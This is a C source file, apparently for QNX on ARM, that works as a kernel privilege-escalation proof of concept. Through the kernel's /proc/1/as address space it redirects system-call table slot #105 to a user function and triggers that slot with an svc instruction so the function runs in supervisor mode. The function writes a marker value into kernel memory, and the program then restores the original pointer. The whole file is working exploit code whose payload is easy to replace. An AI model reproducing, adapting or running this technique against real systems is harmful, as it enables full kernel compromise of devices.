/*
 * phase1_min - reversible ring0 proof (freestanding, session-29 toolchain).
 *
 * Call-table slot #105 (__KER_POWER_SPARE4) is retargeted at payload(), which
 * runs in supervisor mode and writes 0x0BADF00D to the kernel data cell at
 * 0xfe218000. The original pointer is restored afterwards.
 *
 * --dry    verify only; change nothing
 * --force  proceed if slot #105 is not the expected value
 */
typedef unsigned int   u32;
typedef unsigned long long u64;

extern int  open(const char *path, int flags, ...);
extern int  close(int fd);
extern int  pread64(int fd, void *buf, unsigned int n, long long off);
extern int  pwrite64(int fd, const void *buf, unsigned int n, long long off);
extern int  write(int fd, const void *buf, unsigned int n);
extern void exit(int code);
extern int  errno;

#define O_RDWR       2
#define SLOT_VA      0xfe21151cUL
#define SLOT_EXPECT  0xfe1e057cUL
#define CELL_VA      0xfe218000UL
#define MAGIC        0x0BADF00DUL

static int fd = -1;

static unsigned int slen(const char *s) { unsigned int n = 0; while (s[n]) n++; return n; }
static void outs(const char *s) { write(1, s, slen(s)); }
static char *put_u32(char *p, u32 v, int min)
{
    char t[16]; int n = 0;
    if (!v) t[n++] = '0';
    while (v) { int d = (int)(v & 15); t[n++] = (char)(d < 10 ? '0' + d : 'a' + d - 10); v >>= 4; }
    while (n < min) t[n++] = '0';
    while (n) *p++ = t[--n];
    return p;
}
static void out_u32x(u32 v, int w) { char b[16]; char *p = put_u32(b, v, w); write(1, b, (unsigned int)(p - b)); }
static void out_u64x(u64 v) { out_u32x((u32)(v >> 32), 8); out_u32x((u32)v, 8); }
static void nl(void) { outs("\n"); }

static int streq(const char *a, const char *b) { while (*a && *a == *b) { a++; b++; } return *a == *b; }

static int rd32(u64 addr, u32 *out)
{
    int n = pread64(fd, out, 4, (long long)addr);
    if (n != 4) { outs("pread failed at "); out_u64x(addr); outs(" errno="); out_u32x((u32)errno, 0); nl(); return -1; }
    return 0;
}
static int wr32(u64 addr, u32 val)
{
    int n = pwrite64(fd, &val, 4, (long long)addr);
    if (n != 4) { outs("pwrite failed at "); out_u64x(addr); outs(" errno="); out_u32x((u32)errno, 0); nl(); return -1; }
    return 0;
}

__attribute__((noinline, used))
static void payload(void)
{
    *(volatile u32 *)CELL_VA = MAGIC;
}

static void trigger_ring0(void)
{
    register unsigned int r12 __asm__("r12") = 105;
    __asm__ __volatile__("svc #0x51" : "+r"(r12) : : "memory", "cc");
}

int main(int argc, char **argv)
{
    int dry = 0, force = 0, i, rc = 0;
    u32 slot = 0, cell_before = 0, cell_after = 0, p;

    for (i = 1; i < argc; i++) {
        if (streq(argv[i], "--dry")) dry = 1;
        else if (streq(argv[i], "--force")) force = 1;
    }

    fd = open("/proc/1/as", O_RDWR);
    if (fd < 0) { outs("open /proc/1/as failed errno="); out_u32x((u32)errno, 0); nl(); return 1; }

    if (rd32(SLOT_VA, &slot) || rd32(CELL_VA, &cell_before)) return 1;
    p = (u32)(unsigned long)&payload;

    outs("slot105   = "); out_u32x(slot, 8); outs(" (expect "); out_u32x(SLOT_EXPECT, 8); outs(")\n");
    outs("cell      = "); out_u32x(cell_before, 8); nl();
    outs("payload   = "); out_u32x(p, 8); outs(" (bit0="); out_u32x(p & 1u, 0); outs(")\n");

    if (slot != SLOT_EXPECT && !force) { outs("slot mismatch - refusing (use --force)\n"); return 3; }
    if (p & 1u) { outs("payload is Thumb - rebuild with -marm\n"); return 3; }
    if (dry) { outs("dry run: no changes\n"); return 0; }

    outs("writing slot105 -> payload ...\n");
    if (wr32(SLOT_VA, p)) return 1;
    if (rd32(SLOT_VA, &slot)) return 1;
    outs("slot105   = "); out_u32x(slot, 8); outs(" (armed)\n");
    outs("entering ring0 (svc #0x51, r12=105) ...\n");

    trigger_ring0();

    if (rd32(SLOT_VA, &slot)) rc = 1;
    if (rd32(CELL_VA, &cell_after)) rc = 1;
    outs("returned; slot105 = "); out_u32x(slot, 8); outs(", cell = "); out_u32x(cell_after, 8); nl();

    if (wr32(SLOT_VA, SLOT_EXPECT)) rc = 1;
    if (rd32(SLOT_VA, &slot)) rc = 1;
    outs("restored; slot105 = "); out_u32x(slot, 8); nl();

    if (cell_after == MAGIC) { outs("RING0 OK: payload wrote "); out_u32x(MAGIC, 8); nl(); }
    else { outs("RING0 FAILED: expected "); out_u32x(MAGIC, 8); nl(); rc = 4; }

    close(fd);
    return rc;
}
